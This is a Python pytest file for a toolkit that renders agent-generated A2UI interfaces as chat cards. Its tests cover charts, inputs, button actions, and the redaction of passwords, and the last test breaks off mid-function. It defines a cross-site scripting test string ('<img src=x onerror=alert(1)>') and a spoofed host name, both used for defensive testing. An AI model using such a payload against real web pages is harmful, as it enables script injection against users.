"""Tests of the interfaces that an agent draws with A2UI."""

import asyncio
import contextlib
import json
import time
from functools import partial
from pathlib import Path
from typing import Any, cast

import pytest
from ag_ui.core import Event, UserMessage
from pydantic import TypeAdapter

from ag_ui_kit import (
    A2UI,
    Button,
    Card,
    ChatSession,
    Columns,
    ComponentRegistry,
    ConversationStore,
    Input,
    Interaction,
    Labels,
    ScriptedAgent,
    Select,
    Text,
)
from ag_ui_kit.client import a2ui_values
from ag_ui_kit.client.a2ui import (
    ACTION_PREFIX,
    Interfaces,
    UserAction,
    new_surface,
    operations_in,
    shown_text,
    web_address,
)
from ag_ui_kit.client.a2ui_values import InterfaceError
from ag_ui_kit.client.items import ActivityItem, MessageItem, ToolItem
from ag_ui_kit.client.json_text import is_too_deep, replace_texts
from ag_ui_kit.client.patterns import PatternError, Steps, matches
from ag_ui_kit.client.scripted import (
    Step,
    call_frontend_tool,
    call_tool,
    say,
    show_activity,
)
from ag_ui_kit.client.session import SessionListener
from ag_ui_kit.config import (
    MAX_PATTERN_LENGTH,
    MAX_PATTERN_STEPS,
    MAX_PATTERN_VALUE,
)

STREAMS = Path(__file__).parent / "a2ui"
HOSTILE = "<img src=x onerror=alert(1)>"
PIXEL = "data:image/png;base64,iVBORw0KGgo="


def _surface(
    *components: dict[str, Any], data: Any = None, version: str = "v0.9", **more: Any
) -> list[dict[str, Any]]:
    """Write the changes that make an interface."""
    name = {"surfaceId": "s"}
    changes: list[dict[str, Any]] = [
        {"createSurface": name | more},
        {"updateComponents": name | {"components": list(components)}},
        {"updateDataModel": name | {"value": data or {}}},
    ]
    return [{"version": version, **change} for change in changes]


def _drawn(
    *components: dict[str, Any], options: A2UI | None = None, **more: Any
) -> Interfaces:
    """Take an interface."""
    shown = Interfaces(options or A2UI(), Labels())
    shown.apply(_surface(*components, **more))
    return shown


def _same(events: list[Any], _: Any) -> list[Any]:
    """Return the events of a step, whatever the run is."""
    return events


def _first(card: Card | None) -> Any:
    """Return the first widget of a card, whose kind the test knows."""
    assert card is not None
    return card.widgets[0]


def _widgets(*components: dict[str, Any], **more: Any) -> list[Any]:
    """Draw an interface."""
    card = _drawn(*components, **more).draw()
    return card.widgets if card else []


def _root(kind: str, **properties: Any) -> dict[str, Any]:
    return {"id": "root", "component": kind, **properties}


def _send(name: str = "send", **event: Any) -> dict[str, Any]:
    return {"event": {"name": name, **event}}


def _id(*parts: Any) -> str:
    """Return the id of a widget."""
    return f"a2ui{json.dumps(['s', *parts])}"


FORM = [
    _root("Column", children=["name", "send"]),
    {
        "id": "name",
        "component": "TextField",
        "label": "Name",
        "value": {"path": "/name"},
        "checks": [
            {
                "condition": {"call": "required", "args": {"value": {"path": "/name"}}},
                "message": "Write your name.",
            }
        ],
    },
    {
        "id": "send",
        "component": "Button",
        "child": "words",
        "action": _send(context={"name": {"path": "/name"}}),
    },
    {"id": "words", "component": "Text", "text": "Send it"},
]


def _show(*components: dict[str, Any], **more: Any) -> Step:
    return show_activity(
        "a2ui-surface", {"a2ui_operations": _surface(*components, **more)}
    )


def _interfaces(session: ChatSession) -> list[ActivityItem]:
    return [item for item in session.items if isinstance(item, ActivityItem)]


def _action(session: ChatSession) -> dict[str, Any]:
    """Read the message about the last pressed button."""
    message = [m for m in session.messages if isinstance(m, UserMessage)][-1]
    assert isinstance(message.content, str)
    assert message.content.startswith(ACTION_PREFIX)
    action: dict[str, Any] = json.loads(message.content.removeprefix(ACTION_PREFIX))
    return action


# Recorded streams


def _recorded(name: str) -> list[Step]:
    """Read the runs of a recorded stream, one step for each."""
    content = json.loads((STREAMS / f"{name}.json").read_text(encoding="utf-8"))
    runs = [content]
    if isinstance(content, dict):
        runs = content.get("runs") or list(content.values())
    adapter: TypeAdapter[Any] = TypeAdapter(Event)
    steps = []
    for run in runs:
        events = [
            adapter.validate_python(event)
            for event in (run["events"] if isinstance(run, dict) else run)
            if event["type"] not in ("RUN_STARTED", "RUN_FINISHED")
        ]
        steps.append(Step(partial(_same, events)))
    return steps


async def _played(name: str) -> ChatSession:
    """Play a recorded stream to a chat."""
    steps = _recorded(name)
    session = ChatSession(ScriptedAgent(steps), a2ui=A2UI())
    for _ in steps:
        await session.send("Go")
    return session


async def test_a_recorded_stream_of_adk() -> None:
    """Each call of its tool draws a card of its own, so the first one stays as it was."""
    steps = _recorded("adk-express-1.0-live")
    session = ChatSession(ScriptedAgent(steps), a2ui=A2UI())
    await session.send("Create")
    (first,) = _interfaces(session)
    assert first.card is not None
    before = first.card.model_dump_json()
    await session.send("Update")
    first, last = _interfaces(session)
    assert first.card is not None
    assert last.card is not None
    assert first.card.model_dump_json() == before
    after = last.card.model_dump_json()
    for words in ("CPK187_UPDATED", "Gamma", "Delta"):
        assert words in after
        assert words not in before


async def test_a_recorded_stream_of_langgraph() -> None:
    """The result of a tool and a call of `render_a2ui` are both drawn, once."""
    session = await _played("langgraph-live")
    flights, dashboard = _interfaces(session)
    assert flights.card is not None
    assert "DL123" in flights.card.model_dump_json()
    assert dashboard.card is not None
    assert dashboard.card.widgets[0].type == "header"


async def test_a_recorded_stream_of_strands() -> None:
    """Tools without an interface stay as they are."""
    session = await _played("strands-ts-live")
    assert len(_interfaces(session)) == 2
    tools = [item.name for item in session.items if isinstance(item, ToolItem)]
    assert "pieChart" in tools


async def test_a_recorded_recovery() -> None:
    """Only the valid attempt is drawn, and three failures say so once."""
    failed, recovered = _recorded("langgraph-nested-recovery")
    session = ChatSession(ScriptedAgent([failed]), a2ui=A2UI())
    await session.send("Go")
    (item,) = _interfaces(session)
    assert item.card == Card(
        widgets=[Text(text=Labels().interface_failed, style="danger")]
    )
    session = ChatSession(ScriptedAgent([recovered]), a2ui=A2UI())
    await session.send("Go")
    (item,) = _interfaces(session)
    assert item.card is not None
    (row,) = item.card.widgets
    assert isinstance(row, Columns)
    hotel = row.columns[0][0]
    assert hotel.model_dump()["title"] == "The Ritz"
    assert len(row.columns) == 3


# Components


@pytest.mark.parametrize("version", ["v0.9", "v0.9.1", "1.0"])
def test_a_value_is_bound_in_both_versions(version: str) -> None:
    """Each version writes a path in its own way."""
    path = {"@path": "/name"} if version == "1.0" else {"path": "/name"}
    (widget,) = _widgets(
        _root("Text", text=path), data={"name": "Ada"}, version=version
    )
    assert widget.text == "Ada"


def test_version_1_reads_an_object_with_a_path_as_data() -> None:
    """In A2UI 1.0 only the sign @ makes a binding."""
    (widget,) = _widgets(_root("Text", text={"path": "/name"}), version="1.0")
    assert json.loads(widget.text) == {"path": "/name"}


def test_texts_become_titles_and_captions() -> None:
    """Both ways to write a title are read."""
    widgets = _widgets(
        _root("Column", children=["a", "b", "c", "d"]),
        {"id": "a", "component": "Text", "text": "Big", "variant": "h1"},
        {"id": "b", "component": "Text", "text": "#### Small"},
        {"id": "c", "component": "Text", "text": "Note", "variant": "caption"},
        {"id": "d", "component": "Text", "text": "**Words**"},
    )
    assert [widget.type for widget in widgets] == [
        "header",
        "section",
        "text",
        "markdown",
    ]


def test_a_template_repeats_for_each_entry() -> None:
    """A path inside goes on from the entry, and one with a slash from the root."""
    (widget,) = _widgets(
        _root("List", children={"componentId": "row", "path": "/items"}),
        {
            "id": "row",
            "component": "Text",
            "text": {
                "call": "formatString",
                "args": {"value": "${name} in ${/city}"},
            },
        },
        data={"items": [{"name": "Ada"}, {"name": "Grace"}], "city": "Bern"},
    )
    assert widget.text == "- Ada in Bern\n- Grace in Bern"


def test_inputs() -> None:
    """Each input keeps the kind of its value."""
    names = ["text", "long", "secret", "slider", "date", "check", "one", "many"]
    options = [{"label": "Red", "value": "r"}, {"label": "Blue", "value": "b"}]
    widgets = _widgets(
        _root("Column", children=names),
        {"id": "text", "component": "TextField", "label": "Text", "value": "a"},
        {"id": "long", "component": "TextField", "variant": "longText"},
        {"id": "secret", "component": "TextField", "variant": "obscured"},
        {"id": "slider", "component": "Slider", "min": 1, "max": 5, "value": 3},
        {
            "id": "date",
            "component": "DateTimeInput",
            "enableDate": True,
            "value": "2026-12-29T10:00:00Z",
        },
        {"id": "check", "component": "CheckBox", "label": "Agree", "value": True},
        {"id": "one", "component": "ChoicePicker", "options": options, "value": ["b"]},
        {
            "id": "many",
            "component": "ChoicePicker",
            "variant": "multipleSelection",
            "options": options,
            "value": ["r", "b"],
        },
    )
    text, long, secret, slider, date, check, one, many = widgets
    assert (text.label, text.value) == ("Text", "a")
    assert long.multiline
    assert secret.type == "password_input"
    assert (slider.type, slider.min, slider.max, slider.value) == ("slider", 1, 5, 3)
    assert (date.type, date.value, date.time) == ("date_input", "2026-12-29", False)
    assert (check.type, check.value) == ("checkbox", True)
    assert (one.multiple, one.value) == (False, "b")
    assert (many.multiple, many.value) == (True, ["r", "b"])


@pytest.mark.parametrize(
    ("given", "has_date", "has_time", "drawn"),
    [
        ("2026-12-29T10:05:30Z", True, True, "2026-12-29T10:05"),
        ("2026-12-29 10:05", True, True, "2026-12-29T10:05"),
        ("2026-12-29", True, True, None),
        ("10:05:30", False, True, "10:05"),
        ("2026-12-29T10:05", False, True, "10:05"),
        ("next week", True, False, None),
        ("2026-02-30", True, False, None),
        ({"day": 3}, True, True, None),
        (None, False, True, None),
    ],
)
def test_a_date_that_an_agent_sends(
    given: Any, has_date: bool, has_time: bool, drawn: str | None
) -> None:
    """What is no date leaves the box empty, and the agent keeps its own value."""
    (box,) = _widgets(
        _root("DateTimeInput", value=given, enableDate=has_date, enableTime=has_time)
    )
    assert box.type == ("date_input" if has_date else "time_input")
    assert box.value == drawn


@pytest.mark.parametrize(
    "part",
    [
        {"component": "TextField", "variant": "number", "value": "three"},
        {"component": "Slider", "value": {"a": 1}},
        {"component": "Slider", "value": 1e400},
    ],
)
def test_a_number_that_an_agent_sends_and_is_none(part: dict[str, Any]) -> None:
    """The box is empty, and the interface is drawn."""
    (box,) = _widgets({"id": "root", **part})
    kind = "slider" if part["component"] == "Slider" else "number_input"
    assert (box.type, box.value) == (kind, None)


def test_a_component_that_is_not_known_shows_what_it_holds() -> None:
    """Nothing the agent sent is lost."""
    widgets = _widgets(
        _root("FlightCard", title="DL123", origin="SFO", price=99, action=_send("book"))
    )
    assert widgets[0].title == "DL123"
    assert {field.label: field.value for field in widgets[1].fields} == {
        "Origin": "SFO",
        "Price": "99",
    }
    assert widgets[2].type == "button"


@pytest.mark.parametrize(
    ("kind", "drawn"),
    [
        ("BarChart", "bar_chart"),
        ("AreaChart", "line_chart"),
        ("LineChart", "line_chart"),
        ("DonutChart", "pie_chart"),
        ("PieChart", "pie_chart"),
    ],
)
def test_a_chart(kind: str, drawn: str) -> None:
    """The first column names the points, and an empty value is a gap."""
    (chart,) = _widgets(
        _root(
            kind,
            title="Sales",
            unit="k",
            accessibility={"label": "Sales grow."},
            data=[{"label": "Q1", "value": 1}, {"label": 2026, "value": None}],
        )
    )
    assert chart.type == drawn
    assert (chart.title, chart.unit, chart.text) == ("Sales", "k", "Sales grow.")
    assert chart.labels == ["Q1", "2026"]
    if drawn == "pie_chart":
        assert chart.values == [1, None]
    else:
        assert [(one.name, one.values) for one in chart.series] == [
            ("Value", [1, None])
        ]


ROWS = [{"day": "Mon", "in": 3, "out": 5}, {"day": "Tue", "in": 4, "out": None}]


def test_the_other_charts() -> None:
    """The name of a component says which one it asks for."""
    rows = [*ROWS, {"day": "Wed", "in": 1, "out": 2}]
    (points,) = _widgets(_root("ScatterChart", data=rows))
    assert (points.x_label, points.y_label) == ("In", "Out")
    assert [(p.x, p.y) for p in points.series[0].points] == [(3, 5), (1, 2)]
    (grid,) = _widgets(_root("Heatmap", data=ROWS))
    assert grid.type == "heatmap_chart"
    assert (grid.columns, grid.rows) == (["In", "Out"], ["Mon", "Tue"])
    assert grid.values == [[3, 5], [4, None]]
    (radar,) = _widgets(_root("RadarChart", data=rows))
    assert (radar.type, len(radar.series)) == ("radar_chart", 2)
    gauge = _root("GaugeChart", title="Full", value=82, max=90, unit="%")
    assert [w.model_dump(exclude_defaults=True) for w in _widgets(gauge)] == [
        {"title": "Full", "value": 82, "max": 90, "unit": "%"}
    ]
    (ring,) = _widgets(_root("DonutChart", data=ROWS))
    assert ring.ring
    (area,) = _widgets(_root("AreaChart", data=ROWS, stacked=True))
    assert (area.area, area.stacked) == (True, True)
    (bars,) = _widgets(_root("BarChart", data=ROWS, horizontal=True))
    assert bars.horizontal


@pytest.mark.parametrize("name", ["ScatterChart", "GaugeChart", "RadarChart"])
def test_a_chart_that_lacks_its_numbers_shows_what_it_has(name: str) -> None:
    """Nothing the agent sent is lost, and nothing is refused."""
    rows = [{"day": "Mon", "in": 3}]
    (widget,) = _widgets(_root(name, data=rows))
    drawn = {"ScatterChart": "table", "GaugeChart": "bar_chart"}
    assert widget.type == drawn.get(name, "bar_chart")


def test_tabs_and_a_window_become_parts_that_open() -> None:
    """The words of the button that opens a window are the title of the part."""
    tabs, part = _widgets(
        _root("Column", children=["tabs", "modal"]),
        {
            "id": "tabs",
            "component": "Tabs",
            "tabs": [
                {"title": "**One**", "child": "a"},
                {"title": "", "child": "b"},
                {"title": "", "child": "missing"},
            ],
        },
        {"id": "a", "component": "Text", "text": "First"},
        {"id": "b", "component": "Text", "text": "Second"},
        {"id": "modal", "component": "Modal", "trigger": "open", "content": "c"},
        {"id": "open", "component": "Button", "child": "words"},
        {"id": "words", "component": "Text", "text": "Read more"},
        {"id": "c", "component": "Text", "text": "Third"},
    )
    assert [tab.label for tab in tabs.tabs] == ["One", "2"]
    assert [tab.widgets[0].text for tab in tabs.tabs] == ["First", "Second"]
    assert (part.type, part.title, part.open) == ("collapsible", "Read more", False)
    assert part.widgets[0].text == "Third"


def test_a_row_of_more_than_lines_becomes_columns() -> None:
    """The weights are the widths, and a row of short lines stays a line."""
    parts: list[dict[str, Any]] = [
        {"id": "left", "component": "Image", "url": PIXEL, "weight": 1},
        {"id": "right", "component": "Column", "children": ["a", "b"], "weight": 2},
        {"id": "a", "component": "Text", "text": "Shoes", "variant": "h2"},
        {"id": "b", "component": "Text", "text": "Red"},
    ]
    (row,) = _widgets(_root("Row", children=["left", "right"]), *parts)
    assert (row.type, row.widths) == ("columns", [1, 2])
    assert [[w.type for w in column] for column in row.columns] == [
        ["image"],
        ["header", "markdown"],
    ]
    (line,) = _widgets(
        _root("Row", children=["b", "c"]), parts[3], parts[3] | {"id": "c"}
    )
    assert line.text == "Red · Red"


def test_what_lies_too_deep_for_a_card_is_drawn_flat() -> None:
    """A card holds three levels, and no interface is refused for having more."""
    tabs = [
        {
            "id": "root" if n == 0 else f"t{n}",
            "component": "Tabs",
            "tabs": [
                {"title": f"A{n}", "child": f"t{n + 1}"},
                {"title": f"B{n}", "child": f"end{n}"},
            ],
        }
        for n in range(5)
    ]
    ends = [
        {"id": f"end{n}", "component": "Text", "text": f"End {n}"} for n in range(5)
    ]
    (first,) = _widgets(*tabs, *ends, {"id": "t5", "component": "Text", "text": "Low"})
    second = first.tabs[0].widgets[0]
    assert second.type == "tabs"
    deep = second.tabs[0].widgets
    assert {widget.type for widget in deep} == {"section", "markdown"}
    assert "Low" in [getattr(widget, "text", "") for widget in deep]


@pytest.mark.parametrize(
    ("given", "drawn"),
    [
        ({"max": 10, "value": 30}, (0, 10, 1, 10)),
        ({"min": 0, "max": 1, "value": 0.25}, (0, 1, 0.01, 0.25)),
        ({"max": 100, "steps": 20, "value": 5}, (0, 100, 5, 5)),
        ({"max": 1, "steps": 4}, (0, 1, 0.25, None)),
        ({"max": 10, "steps": 1e-320}, (0, 10, 10, None)),
    ],
)
def test_a_slider(given: dict[str, Any], drawn: tuple[Any, ...]) -> None:
    """A number outside has its place at the end, and a short way has small steps."""
    (box,) = _widgets(_root("Slider", **given))
    assert (box.min, box.max, box.step, box.value) == drawn


@pytest.mark.parametrize(
    ("kind", "field", "kept"),
    [
        *(
            (kind, "series", [("Late", [2, None, 2]), ("Orders", [0, 1, 2])])
            for kind in ("Bar", "Line", "Radar")
        ),
        ("Pie", "values", [2, None, 2]),
        ("Heatmap", "values", [[2, 0], [None, 1], [2, 2]]),
        ("Scatter", "series", [("Orders", [(2, 0), (2, 2)])]),
    ],
)
@pytest.mark.parametrize("number", [1e305, 10**400], ids=["large", "endless"])
def test_a_number_that_no_chart_takes_is_a_gap(
    kind: str, field: str, kept: list[Any], number: float
) -> None:
    """The other values are drawn."""
    rows = [{"day": n, "late": number if n == 1 else 2, "orders": n} for n in range(3)]
    (chart,) = _widgets(_root(f"{kind}Chart", data=rows))
    assert chart.type == f"{kind.lower()}_chart"
    shown = getattr(chart, field)
    if kind == "Scatter":
        shown = [(one.name, [(p.x, p.y) for p in one.points]) for one in shown]
    elif field == "series":
        shown = [(one.name, one.values) for one in shown]
    assert shown == kept


def test_a_slider_without_a_way_is_a_box() -> None:
    """There is no place between two ends that are the same."""
    (box,) = _widgets(_root("Slider", min=5, max=5, value=5))
    assert (box.type, box.value) == ("number_input", 5)


def test_a_choice_has_the_look_that_the_agent_asks_for() -> None:
    """A list for check boxes, and a search for a filter."""
    (box,) = _widgets(
        _root("ChoicePicker", options=["a"], displayStyle="checkbox", filterable=True)
    )
    assert (box.look, box.search, box.multiple) == ("list", True, False)


def test_a_film_plays_only_from_a_named_server() -> None:
    """From any other server it is a link, which asks for nothing."""
    hosts = A2UI(picture_hosts=["good.example"])
    for name, kind in (("Video", "video"), ("AudioPlayer", "audio")):
        part = _root(name, url="https://good.example/a.mp4", description="Packing")
        (player,) = _widgets(part, options=hosts)
        assert (player.type, player.title) == (kind, "Packing")
        assert [w.type for w in _widgets(part)] == ["markdown"]
        other = part | {"url": "https://good.example.evil.example/a.mp4"}
        assert [w.type for w in _widgets(other, options=hosts)] == ["markdown"]


def test_a_chart_with_several_series() -> None:
    """Each row of numbers is a series, and one that is too short ends in gaps."""
    series = [{"name": "A", "data": [1, 2, 3]}, {"name": "B", "data": [4, 1e400]}]
    (chart,) = _widgets(_root("BarChart", labels=["x", "y", "z"], series=series))
    assert [(one.name, one.values) for one in chart.series] == [
        ("A", [1, 2, 3]),
        ("B", [4, None, None]),
    ]


def test_the_names_of_a_chart_are_no_series() -> None:
    """They can be numbers, such as years."""
    rows = [{"label": 2025, "value": 10}, {"label": 2026, "value": 20}]
    (bars,) = _widgets(_root("BarChart", data=rows))
    assert bars.labels == ["2025", "2026"]
    assert [one.values for one in bars.series] == [[10, 20]]
    (pie,) = _widgets(_root("PieChart", data=rows))
    assert (pie.labels, pie.values) == (["2025", "2026"], [10, 20])


def test_a_chart_without_numbers_is_a_table() -> None:
    """Nothing the agent sent is lost."""
    rows = [{"label": "Q1", "value": "none"}]
    table, more = _widgets(_root("BarChart", title="Sales", data=rows, unit="k"))
    assert [(f.label, f.value) for f in more.fields] == [("Unit", "k")]
    assert (table.type, table.caption) == ("table", "Sales")
    assert table.rows == [["Q1", "none"]]


# Pressed buttons


def test_a_failed_check_sends_nothing() -> None:
    """The user reads what is wrong below the input."""
    shown = _drawn(*FORM)
    shown.draw()
    assert shown.act(_id("send"), {_id("name"): ""}) is None
    card = shown.draw()
    assert card is not None
    assert Text(text="Write your name.", style="danger") in card.widgets


def test_a_pressed_button_sends_its_context() -> None:
    """The values are those that the user typed."""
    shown = _drawn(*FORM)
    shown.draw()
    action = shown.act(_id("send"), {_id("name"): "Ada"})
    assert isinstance(action, UserAction)
    assert action.text == "Send it"
    sent = json.loads(action.content.removeprefix(ACTION_PREFIX))
    assert (sent["name"], sent["surfaceId"]) == ("send", "s")
    assert sent["context"] == {"name": "Ada"}
    assert "dataModel" not in sent


def test_a_check_with_an_unknown_function_lets_the_user_go_on() -> None:
    """The agent checks such a value itself."""
    shown = _drawn(
        _root("Button", label="Go", action=_send(), checks=[{"call": "isPrime"}])
    )
    shown.draw()
    assert shown.act(_id("root"), {}) is not None


def test_each_action_of_an_unknown_component_has_its_own_button() -> None:
    """A press on one must not send the event of the other."""
    shown = _drawn(
        _root(
            "Offer",
            title="A trip",
            onAccept={"event": {"name": "accept"}},
            onReject={"event": {"name": "reject"}},
        )
    )
    card = shown.draw()
    assert card is not None
    buttons = {w.label: w.id for w in card.widgets if isinstance(w, Button)}
    assert list(buttons) == ["Accept", "Reject"]
    for label, widget_id in buttons.items():
        action = shown.act(widget_id, {})
        assert isinstance(action, UserAction)
        sent = json.loads(action.content.removeprefix(ACTION_PREFIX))
        assert sent["name"] == str(label).lower()


def test_all_inputs_are_checked_when_all_data_is_sent() -> None:
    """A button without a context sends the whole data model too."""
    form = [
        part | {"action": _send()} if part["id"] == "send" else part for part in FORM
    ]
    shown = _drawn(*form, sendDataModel=True)
    shown.draw()
    assert shown.act(_id("send"), {_id("name"): ""}) is None
    shown.draw()
    action = shown.act(_id("send"), {_id("name"): "Ada"})
    assert isinstance(action, UserAction)
    sent = json.loads(action.content.removeprefix(ACTION_PREFIX))
    assert sent["dataModel"]["name"] == "Ada"


@pytest.mark.parametrize(
    ("text", "kind", "words"),
    [
        ("# Trip", "header", "Trip"),
        ("### Trip ###", "header", "Trip"),
        ("#### Trip", "section", "Trip"),
        ("####### Trip", "markdown", "####### Trip"),
        ("#Trip", "markdown", "#Trip"),
        ("#", "markdown", "#"),
    ],
)
def test_a_heading_in_markdown(text: str, kind: str, words: str) -> None:
    """Up to six signs and a space make one."""
    widget = _first(_drawn(_root("Text", text=text)).draw())
    assert widget.type == kind
    assert (getattr(widget, "text", "") or getattr(widget, "title", "")) == words


def test_a_long_row_of_spaces_takes_no_time() -> None:
    """A regular expression took hours for it."""
    text = "# a" + " " * 50_000 + "b"
    started = time.perf_counter()
    _drawn(_root("Text", text=text)).draw()
    assert time.perf_counter() - started < 2


def test_an_agent_cannot_write_what_the_user_typed() -> None:
    """Only a saved chat holds such a change."""
    shown = _drawn(_root("TextField", label="Name"))
    shown.apply([{"userInput": {"surfaceId": "s", "id": _id("root"), "value": "x"}}])
    assert _first(shown.draw()).value == ""


def test_a_typed_value_stays_when_an_earlier_interface_goes() -> None:
    """The id of an input does not depend on the place of its interface."""

    def make(name: str) -> list[dict[str, Any]]:
        parts = [
            _root("Column", children=["note", "send"]),
            {"id": "note", "component": "TextField", "label": "Note"},
            {
                "id": "send",
                "component": "Button",
                "label": "Go",
                "action": _send(),
                "checks": [{"condition": False, "message": "No."}],
            },
        ]
        surface = {"surfaceId": name}
        return [
            {"createSurface": surface},
            {"updateComponents": surface | {"components": parts}},
        ]

    def notes(shown: Interfaces) -> list[tuple[str, str]]:
        card = shown.draw()
        assert card is not None
        return [(w.id, w.value) for w in card.widgets if isinstance(w, Input)]

    shown = Interfaces(A2UI(), Labels())
    shown.apply([*make("first"), *make("second")])
    (first, _), (second, _) = notes(shown)
    button = second.replace('"note"', '"send"')
    assert shown.act(button, {first: "one", second: "two"}) is None
    shown.apply(make("first"))
    assert sorted(notes(shown)) == [(first, ""), (second, "two")]
    shown.apply([{"deleteSurface": {"surfaceId": "first"}}])
    assert notes(shown) == [(second, "two")]
    again = Interfaces(A2UI(), Labels())
    again.apply(json.loads(json.dumps(shown.operations())), is_saved=True)
    assert notes(again) == [(second, "two")]


def test_a_password_is_not_saved() -> None:
    """Neither a bound nor an unbound one."""
    for more in ({}, {"value": {"path": "/deep/secret"}}):
        shown = _drawn(
            _root("Column", children=["secret", "send"]),
            {"id": "secret", "component": "TextField", "variant": "obscured", **more},
            {
                "id": "send",
                "component": "Button",
                "label": "Go",
                "action": _send(),
                "checks": [{"condition": False, "message": "No."}],
            },
        )
        shown.draw()
        assert shown.act(_id("send"), {_id("secret"): "hunter2"}) is None
        assert "hunter2" not in str(shown._surfaces)
        card = shown.draw()
        assert card is not None
        assert "hunter2" not in card.model_dump_json()
        assert "hunter2" not in json.dumps(shown.operations())


def test_a_password_is_not_saved_after_two_presses_of_one_drawing() -> None:
    """A click that ends with an error leaves the drawing as it was."""
    shown = _drawn(
        _root("Column", children=["secret", "send"]),
        {
            "id": "secret",
            "component": "TextField",
            "variant": "obscured",
            "value": {"path": "/secret"},
        },
        {
            "id": "send",
            "component": "Button",
            "label": "Go",
            "action": {
                "event": {"name": "go", "context": {"code": {"path": "/secret"}}}
            },
        },
    )
    shown.draw()
    for _ in range(2):
        action = shown.act(_id("send"), {_id("secret"): "hunter2"})
        assert isinstance(action, UserAction)
        assert "hunter2" in action.content
        assert "hunter2" not in action.kept
        assert "hunter2" not in str(shown._surfaces)


@pytest.mark.parametrize("depth", [0, 200])
@pytest.mark.parametrize("escaped", [False, True])
def test_a_text_is_replaced_wherever_it_stands(depth: int, escaped: bool) -> None:
    """Also below the limit on nesting, and with any sign written as an escape."""
    said = json.dumps('Code: "hunter2" 日')
    if escaped:
        said = said.replace("C", r"\u0043", 1)
    text = "[" * depth + f'{{"a": [{said}], "b": 1}}' + "]" * depth
    assert is_too_deep(text) is (depth > 0)
    texts = {'Code: "hunter2" 日': 'Code: ""'}
    changed = replace_texts(text, texts)
    assert changed == text.replace(said, json.dumps('Code: ""'))
    for _ in range(3):
        text, changed = (
            json.dumps({"arguments": text}),
            json.dumps({"arguments": changed}),
        )
        assert replace_texts(text, texts) == changed


def test_a_password_that_the_agent_gives_is_not_shown() -> None:
    """Its box is empty, and what the user typed takes the place of what was given."""
    parts = [
        _root("Column", children=["code", "send"]),
        {
            "id": "code",
            "component": "TextField",
            "variant": "obscured",
            "value": {"path": "/code"},
        },
        {
            "id": "send",
            "component": "Button",
            "label": "Go",
            "action": {"event": {"name": "go", "context": {"code": {"path": "/code"}}}},
        },
    ]
    shown = _drawn(*parts, data={"code": "given"})
    card = shown.draw()
    assert card is not None
    assert "given" not in card.model_dump_json()
    assert "given" not in json.dumps(shown.operations())
    action = shown.act(_id("send"), {_id("code"): ""})
    assert isinstance(action, UserAction)
    assert "given" not in action.content


def test_no_text_of_an_interface_names_a_password() -> None:
    """The words of a pressed button and of a failed check are shown and kept."""
    path = {"path": "/code"}
    said = {
        "call": "formatString",
        "args": {"value": "The code is ${/code}!"},
        "returnType": "string",
    }

    def form(is_right: bool) -> Interfaces:
        return _drawn(
            _root("Column", children=["code", "send"]),
            {
                "id": "code",
                "component": "TextField",
                "variant": "obscured",
                "value": path,
                "checks": [{"condition": is_right, "message": said}],
            },
            {
                "id": "send",
                "component": "Button",
                "label": "Go",
                "action": {
                    "event": {
                        "name": "go",
                        "context": {"code": path, "said": said},
                        "userMessage": said,
                    }
                },
            },
            sendDataModel=True,
        )

    shown = form(True)
    shown.draw()
    action = shown.act(_id("send"), {_id("code"): "hunter2"})
    assert isinstance(action, UserAction)
    assert action.text == "The code is !"
    sent, kept = (
        json.loads(text.removeprefix(ACTION_PREFIX))
        for text in (action.content, action.kept)
    )
    assert sent["context"] == {"code": "hunter2", "said": "The code is hunter2!"}
    assert sent["dataModel"]["code"] == "hunter2"
    assert "hunter2" not in action.kept
    assert kept["context"] == {"code": "", "said": "The code is !"}
    assert {k for k in sent if sent[k] != kept[k]} == {"context", "dataModel"}
    shown = form(False)
    shown.draw()
    assert shown.act(_id("send"), {_id("code"): "hunter2"}) is None
    assert Text(text="The code is !", style="danger") in shown.draw().widgets  # type: ignore[union-attr]


def test_a_failed_check_that_brings_its_own_text_names_no_password() -> None:
    """The result of a rule can hold any part of the data."""
    shown = _drawn(
        _root("Column", children=["code", "send"]),
        {
            "id": "code",
            "component": "TextField",
            "variant": "obscured",
            "value": {"path": "/check/message"},
        },
        {
            "id": "send",
            "component": "Button",
            "label": "Go",
            "action": _send(),
            "checks": [{"condition": {"path": "/check"}}],
        },
        data={"check": {"valid": False, "message": ""}},
    )
    shown.draw()
    assert shown.act(_id("send"), {_id("code"): "hunter2"}) is None
    card = shown.draw()
    assert card is not None
    assert "hunter2" not in card.model_dump_json()
    assert [w for w in card.widgets if isinstance(w, Text) and w.style == "danger"]


@pytest.mark.parametrize("more", [{}, {"value": {"path": "/deep/secret"}}])
@pytest.mark.parametrize(
    "change",
    [
        # The field shows its text from now on, is gone, or cannot be drawn any more
        {"id": "secret", "component": "TextField", "label": "Name"},
        {"id": "root", "component": "Column", "children": ["send"]},
        {"id": "root", "component": "Column", "child": "root"},
    ],
)
def test_a_password_is_not_saved_after_a_change(
    more: dict[str, Any], change: dict[str, Any]
) -> None:
    """The last drawing does not decide what was a password."""
    if change["id"] == "secret":
        change = change | more
    shown = _drawn(
        _root("Column", children=["secret", "send"]),
        {"id": "secret", "component": "TextField", "variant": "obscured", **more},
        {
            "id": "send",
            "component": "Button",
            "label": "Go",
            "action": _send(),
            "checks": [{"condition": False, "message": "No."}],
        },
    )
    shown.draw()
    assert shown.act(_id("send"), {_id("secret"): "hunter2"}) is None
    shown.apply([{"updateComponents": {"surfaceId": "s", "components": [change]}}])
    with contextlib.suppress(InterfaceError):
        shown.draw()
    assert "hunter2" not in str(shown._surfaces)


# The chat


async def test_the_agent_hears_of_a_pressed_button() -> None:
    """The chat shows the words of the button, and the agent gets the values."""
    agent = ScriptedAgent([_show(*FORM), say("Thank you.")])
    session = ChatSession(agent, a2ui=A2UI())
    await session.send("A form")
    (item,) = _interfaces(session)
    await session.interact(
        Interaction(item_id=item.id, widget_id=_id("send"), values={_id("name"): "Ada"})
    )
    assert _action(session)["context"] == {"name": "Ada"}
    message = [m for m in session.items if isinstance(m, MessageItem)][-2]
    assert (message.text, message.pressed) == ("Send it", True)
    assert not session.can_edit(message)
    assert len(agent.inputs) == 2


async def test_off_by_default() -> None:
    """Without the option an interface is an activity as before, and is not drawn."""
    agent = ScriptedAgent([_show(*FORM)])
    session = ChatSession(agent)
    await session.send("A form")
    (item,) = _interfaces(session)
    assert item.card is None or "Send it" not in [
        getattr(widget, "label", "") for widget in item.card.widgets
    ]
    assert not agent.inputs[0].tools


async def test_a_function_of_the_application_wins() -> None:
    """An application that draws the activity itself keeps doing so."""
    cards = ComponentRegistry()

    @cards.activity("a2ui-surface")
